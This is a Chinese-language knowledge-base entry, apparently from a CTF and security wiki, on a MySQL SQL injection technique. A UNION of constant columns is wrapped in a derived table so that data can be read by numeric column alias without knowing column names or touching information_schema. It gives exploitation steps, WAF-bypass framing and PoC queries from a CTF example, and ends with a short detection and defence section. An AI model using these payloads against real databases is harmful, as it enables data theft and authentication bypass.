---
id: web-generic-sqli-mysql-derived-table-ordinal-column-alias
title: MySQL 无列名注入：select 1,2 union select * 派生表后按数字列名 `2` 直接取未知列数据
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-derived-table-ordinal-column-alias-injection
tags:
- sqli
- mysql
- union
- column-name-bypass
- derived-table
- ordinal
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:19:15+08:00'
  notes: 已对照原文及图04核对：select 1,2 union select * from ctf_test 列名为 1/2、派生表 select \`2\` ... limit 1,1 取第 2 列数据与原文一致；原文未标版本，无 CVE。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-derived-table-ordinal-column-alias/
draft: false
kb_aliases:
- 无列名注入
- 数字列名注入
- select `2` from 派生表
- union select 1,2 列别名
- 按位置取列
---

## 一句话结论

不知道列名（或列名被 WAF 拦）时，先 `select 1,2 union select * from t` 让结果集列名变成常量列名 `1`、`2`，再把该 union 包成派生表按数字列名引用：`select \`2\` from (select 1,2 union select * from ctf_test)x limit 1,1` 就能按列位置取到第 2 列（如 pwd）的数据，完全不需要任何真实列名。

## 原理

- UNION 的结果集列名取自第一条 SELECT 的列名：`select 1,2 union select * from t` 的两列列名就是 `1` 与 `2`（MySQL 允许数字作列标识符，用反引号包起来引用 `` `1` ``/`` `2` ``）。
- 把这条 union 包成派生表 `( ... )x` 后，外层可以 `select \`2\` from ...x` 引用列名 "2"，返回值是 union 结果第 2 列——即 `select *` 的第 2 个字段（如 pwd）的真实数据。
- 因此不需要 information_schema、不需要知道表结构：只要知道列数（`order by N` 或逐步 `union select 1,2,...` 测出）就能按位置读任意列。
- 原文示例：ctf_test 有 user、pwd 两列，`select 1,2 union select * from ctf_test` 结果（union 去重后）为 (1,2) 与 (2, flag{OK_t72})；`select \`2\` from (select 1,2 union select * from ctf_test)x limit 1,1` 取到 flag{OK_t72}，去掉 limit 时返回 2、flag{OK_t72} 两行。

## 触发条件

- 存在 UNION 注入，且可确定列数（order by 或递增 union）。
- 不知道列名，或列名字符/关键字被 WAF 过滤无法直接写列名。
- MySQL/MariaDB 支持派生表（5.x+，派生表必须有别名）。

## 利用步骤

1. 用 `order by N` 或 `union select 1,2,3...` 确定列数并占回显位。
2. 执行 `select 1,2 union select * from <table>`：列名成为 1、2（数字），行里是真实数据。
3. `select \`2\` from (select 1,2 union select * from <table>)x limit 0,1` 按位置逐行取第 2 列数据（limit n,1）。
4. 需要时在外层加 where 用数字列名比较（如 `where \`2\` like 'flag%'`）或继续 union 拼接。
5. 拿到数据（可作登录伪造/拖库/取 flag）。

## PoC

```sql
select 1,2 union select * from ctf_test;
-- 列名 = 1, 2；union 去重后行为 (1,2) 与 (2, <pwd>)
select `2` from (select 1,2 union select * from ctf_test)x limit 1,1;   -- 第 2 列数据（如 flag{OK_t72}）
select `2` from (select 1,2 union select * from ctf_test)x;             -- 2, flag{OK_t72} 两行
```

## 变体与关联

- 其他「不知道列名直接取数」思路：[[web-generic-sqli-mysql8-table-row-constructor-lexicographic-blind]]（MySQL 8 TABLE + 行构造器字典序比较）、[[web-generic-sqli-mysql8-table-keyword-exp-error-bypass]]（TABLE 无列名报错）。
- 列名枚举互补：[[web-generic-sqli-mysql-join-using-duplicate-column-name-leak]]（自连接 Duplicate column name 报错逐个露列名）。
- 变体：列数多时写 `select 1,2,3,...`；外层可 `where \`N\`` 做条件/盲注；`select \`2\` ... limit n,1` 逐行输出；MariaDB 同样适用。
- 边界：不能 UNION 或只能 select 单列时不成立；派生表必须带别名。

## 检测与防御

- 参数化查询/白名单；对 `union select 1,2` 与反引号数字列名（`` `2` ``）组合的请求做 WAF 拦截。
- 检测：请求/日志出现 `union select 1,2`、`from (select` 派生表与反引号数字列名。
